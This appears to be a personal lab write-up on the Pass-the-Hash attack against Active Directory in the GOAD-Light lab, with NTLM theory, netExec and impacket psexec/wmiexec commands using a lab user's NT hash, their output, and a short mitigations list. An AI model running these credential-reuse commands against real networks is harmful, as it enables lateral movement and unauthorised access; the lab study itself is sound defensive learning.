### Pass-The-Hash

# Environment : GOAD-Light

# Theory 

The theory behind this AD attack is easy. If we know the NT hash (commonly called NTLM Hash) of one user, instead of retriving the password in plaintext, we use the hash as the password. It can be so, because of the way NTLM authentication works. 

In the NTLM authentiction, there's no plaintext password. Only the user's password-derived hash, the NT hash, is needed in this challenge-response type of authentication. 

When the user wants to connect to a service, it sends an authentication request to the server. The server responds with an NTLM challenge. The user encrypt the challenge using its NT hash and sends the response to the server, that forwards it to the DC. The DC, that knows the user's hash, does the same and then verifies the response sent by the user with its own. If the responses matches, the DC allow the connection to the service.

# Technique

First scenario : we found the NT hash of a user looking at SMB shares. Let's say that thanks to enumeration we have all these information :

User : robb.stark
NT hash : 831486ac7f26860c9e2f51ac91e1a07a
Domain : north.sevenkingdoms.local
IP : 192.168.56.11

We can verify that the hash does connect to the VM with netExec :

```bash
└─$ nxc smb 192.168.56.11 -u robb.stark -H 831486ac7f26860c9e2f51ac91e1a07a 
SMB         192.168.56.11   445    WINTERFELL       [*] Windows 10 / Server 2019 Build 17763 x64 (name:WINTERFELL) (domain:north.sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.56.11   445    WINTERFELL       [+] north.sevenkingdoms.local\robb.stark:831486ac7f26860c9e2f51ac91e1a07a (Pwn3d!)
```

It does, so we can connect to the user session using impacket suite. The following commands often requires the user to have privileges to run and should give us a shell. Unfortunately, GOAD-Light doesn't have any scenario for Pass-the-Hash attack, so I could connect using the NT hash of the user but I was unable to get a shell

```bash
└─$ impacket-psexec -debug -hashes :831486ac7f26860c9e2f51ac91e1a07a 'north.sevenkingdoms.local/robb.stark@192.168.56.11'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[+] Impacket Library Installation Path: /usr/lib/python3/dist-packages/impacket
[+] StringBinding ncacn_np:192.168.56.11[\pipe\svcctl]
[*] Requesting shares on 192.168.56.11.....
[*] Found writable share ADMIN$
[*] Uploading file UCEylqbs.exe
[*] Opening SVCManager on 192.168.56.11.....
[*] Creating service gYZa on 192.168.56.11.....
[*] Starting service gYZa.....
Traceback (most recent call last):
  File "/usr/share/doc/python3-impacket/examples/psexec.py", line 165, in doStuff
    fid_main = self.openPipe(s,tid,r'\RemCom_communicaton',0x12019f)
  File "/usr/share/doc/python3-impacket/examples/psexec.py", line 115, in openPipe
    raise Exception('Pipe not ready, aborting')
Exception: Pipe not ready, aborting
[+] Pipe not ready, aborting
[*] Opening SVCManager on 192.168.56.11.....
[-] Error performing the uninstallation, cleaning up
```

In a real engagement, we would not use -debug flag. Here's we connected, meaning the NT Hash worked, so the Pass-the-Hash attack worked, but we couln't get a shell. We still get the essence of PtH attacks. If we are blocked, we can still try other protocol such wmiexec, etc...

```bash
└─$ impacket-wmiexec -debug -hashes :831486ac7f26860c9e2f51ac91e1a07a 'north.sevenkingdoms.local/robb.stark@192.168.56.11'
```

Still I couldn't get a shell using that method.

# Mitigations

- Use Windows Defender Credential Guard, that isolate sensitive credentials, such as hashes, Kerberos tickets, etc...
- Restrict NTLM authentication
- Apply least privileges policy
- Monitor suspect and unexpected authentication
